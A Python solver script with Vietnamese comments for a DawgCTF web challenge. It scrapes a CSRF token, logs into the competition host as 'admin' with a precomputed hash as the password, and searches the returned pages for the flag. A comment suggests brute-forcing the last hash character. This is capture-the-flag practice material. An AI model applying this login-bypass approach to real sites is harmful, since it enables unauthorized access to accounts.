import requests
import re

# CẤU HÌNH
TARGET_URL = "https://teleleak.umbccd.net"
USERNAME = "admin"
# Chuỗi hash mới nhất bạn vừa tìm được từ Colab
FINAL_HASH = "e732dc300c1fb000000200030f41e0263ce0af0b90e077a0000f6f70c60fb000"

session = requests.Session()
# Một số bài CTF yêu cầu User-Agent để tránh bị coi là bot
session.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
})

def get_csrf():
    res = session.get(f"{TARGET_URL}/login")
    match = re.search(r'name="_csrf" value="([^"]+)"', res.text)
    return match.group(1) if match else None

def solve():
    csrf = get_csrf()
    if not csrf:
        print("[-] Không lấy được CSRF token")
        return

    data = {
        "username": USERNAME,
        "password": FINAL_HASH,
        "_csrf": csrf
    }
    
    print(f"[*] Đang thực hiện đăng nhập vào {TARGET_URL}...")
    # Không tự động redirect để kiểm tra xem server có chuyển hướng thành công không
    response = session.post(f"{TARGET_URL}/login", data=data, allow_redirects=False)
    
    # Nếu thành công, mã trạng thái sẽ là 302 (Redirect)
    if response.status_code == 302:
        dest = response.headers.get('Location')
        
        # Nếu Location KHÔNG chứa chữ 'error', nghĩa là đăng nhập THÀNH CÔNG!
        if "error" not in dest:
            print(f"[+++] ĐĂNG NHẬP THÀNH CÔNG! Server điều hướng đến: {dest}")
            
            # Truy cập trang đích để lấy Flag
            target_page = TARGET_URL + dest if dest.startswith("/") else f"{TARGET_URL}/{dest}"
            print(f"[*] Đang truy cập {target_page}...")
            
            final_res = session.get(target_page)
            print("\n" + "="*50)
            print("NỘI DUNG TRANG WEB:")
            print("="*50)
            print(final_res.text)
            print("="*50)
            
            # Tìm flag định dạng DawgCTF{...}
            flags = re.findall(r'DawgCTF\{.*?\}', final_res.text)
            if flags:
                print(f"\n[!!!] BINGO! FLAG CỦA BẠN LÀ: {flags[0]}")
            else:
                # Đôi khi flag nằm ở /archives.html, hãy kiểm tra thêm
                print("[?] Không thấy flag ở trang này, đang thử kiểm tra /archives.html...")
                archives_res = session.get(f"{TARGET_URL}/archives.html")
                print(archives_res.text)
        else:
            print(f"[-] Đăng nhập thất bại. Server vẫn báo lỗi: {dest}")
            print("Gợi ý: Thử brute-force ký tự cuối cùng (vị trí 64) thêm lần nữa.")
    else:
        print(f"[-] Phản hồi lạ từ server. Status code: {response.status_code}")

if __name__ == "__main__":
    solve()